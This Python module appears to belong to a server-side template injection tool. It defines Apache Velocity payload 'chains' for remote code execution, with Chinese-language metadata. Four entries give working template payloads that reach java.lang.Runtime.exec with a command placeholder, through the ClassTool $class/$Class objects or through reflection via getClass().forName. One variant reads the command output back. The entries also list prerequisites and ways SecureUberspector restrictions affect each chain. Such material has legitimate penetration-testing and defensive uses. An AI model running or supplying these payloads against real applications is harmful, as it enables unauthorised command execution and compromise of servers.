"""Velocity object-chain skeletons."""

from __future__ import annotations

from .base import chain

CHAINS = (
    chain(
        id="velocity-class-runtime",
        engine="velocity",
        name="Velocity $class.inspect→Runtime",
        category="rce",
        chain_skeleton='#set($rt = $class.inspect("java.lang.Runtime").type.getRuntime())$rt.exec("{CMD}")',
        entry_object="$class（Velocity Tools ClassTool）",
        steps=(
            "调用 $class.inspect('java.lang.Runtime') 得到 ClassTool 包装",
            "经 .type 取 Class 对象并调用 getRuntime()",
            "通过 $rt.exec('{CMD}') 触发方法调用",
        ),
        engine_version="Velocity 1.7 / 2.x；$class 依赖 Velocity Tools",
        prerequisites=("ClassTool 被注入为 $class", "SecureUberspector 未阻止 inspect/Runtime 方法"),
        limitations="$class/$Class 仅在 Velocity Tools 上下文或应用主动注入时存在；SecureUberspector/introspector 限制可阻止。",
        placeholder_names=("CMD",),
        risk_note="依赖 Velocity Tools 暴露 ClassTool；无工具类或启用严格 Uberspector 时不适用。",
    ),
    chain(
        id="velocity-classtool-runtime",
        engine="velocity",
        name="Velocity $Class.inspect→Runtime",
        category="rce",
        chain_skeleton='#set($rt = $Class.inspect("java.lang.Runtime").type)$rt.getRuntime().exec("{CMD}")',
        entry_object="$Class（ClassTool）",
        steps=(
            "用 $Class.inspect 取得 Runtime 类型对象",
            "调用 $rt.getRuntime().exec('{CMD}')",
            "按 Velocity 配置核对方法返回值",
        ),
        engine_version="Velocity 1.7 / 2.x；$Class 工具上下文",
        prerequisites=("$Class 工具被注入", "方法调用未被限制"),
        limitations="与 $class 链同类；工具注入名、SecureUberspector 与 Runtime 方法限制都会影响。",
        placeholder_names=("CMD",),
        risk_note="仅当上下文暴露 $Class 工具时可用；工具名与 Uberspector 配置需核对。",
    ),
    chain(
        id="velocity-reflection-runtime",
        engine="velocity",
        name="Velocity 字符串反射→Runtime",
        category="rce",
        chain_skeleton='#set($e="")#set($run=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))#set($p=$run.exec("{CMD}"))',
        entry_object="任意字符串（经 getClass 进入反射）",
        steps=(
            "从空字符串取得 Class，再 forName('java.lang.Runtime')",
            "用 getMethod('getRuntime', null).invoke(null, null) 获得 Runtime 实例",
            "调用 $run.exec('{CMD}')",
        ),
        engine_version="Velocity 1.7 / 2.x",
        prerequisites=("Class.forName/反射方法未被 SecureUberspector 限制", "introspector.restrict.* 未拦截 getClass/forName/invoke"),
        limitations="无需 $class 工具但需要完整反射；Java 模块化/安全管理器、SecureUberspector 与模板方法白名单会限制。",
        placeholder_names=("CMD",),
        risk_note="无 $class 时的反射路线；SecureUberspector 或限制 introspector 通常可阻断。",
    ),
    chain(
        id="velocity-reflection-read",
        engine="velocity",
        name="Velocity 反射执行并读取输出",
        category="rce",
        chain_skeleton='#set($e="")#set($run=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))#set($p=$run.exec("{CMD}"))#set($br=new java.io.BufferedReader(new java.io.InputStreamReader($p.getInputStream())))#set($line=$br.readLine())$line',
        entry_object="空字符串 + 反射得到的 Runtime 实例",
        steps=(
            "用 forName/getMethod/invoke 取得 Runtime 并 exec('{CMD}')",
            "new BufferedReader(new InputStreamReader($p.getInputStream()))",
            "readLine() 取首行并输出",
        ),
        engine_version="Velocity 1.7 / 2.x",
        prerequisites=("反射链可用", "new 与 java.io 构造器在模板中可用", "Uberspector 未阻止输入流/BufferedReader 调用"),
        limitations="依赖 new 构造 BufferedReader/InputStreamReader 与可读的进程输出；输出编码、只读首行与沙箱会限制。",
        placeholder_names=("CMD",),
        risk_note="读取输出需反射链与 new/IO 调用均可用；仅读取首行，实际输出处理需按环境调整。",
    ),
    chain(
        id="velocity-secure-note",
        engine="velocity",
        name="Velocity SecureUberspector 说明",
        category="sandbox_bypass",
        chain_skeleton="#* SecureUberspector 或 introspector.restrict.* 会阻止 forName/反射链；$class/$Class 依赖 ClassTool 注入；方法白名单与 Java 安全管理器需一并核对 *#",
        entry_object="不适用（说明性条目）",
        steps=(
            "确认 VelocityEngine 是否使用 SecureUberspector",
            "确认 introspector.restrict.* 配置与 ClassTool 注入情况",
            "核对目标 Java 版本、模块封装与安全管理器",
        ),
        engine_version="Velocity 1.7 / 2.x",
        prerequisites=("已确认 Uberspector 配置", "已确认 Velocity Tools 注入"),
        limitations="说明性条目；不构成载荷。",
        placeholder_names=(),
        risk_note="SecureUberspector/introspector 限制是最关键边界；ClassTool 暴露与否则决定 $class 链是否存在。",
    ),
)

__all__ = ["CHAINS"]
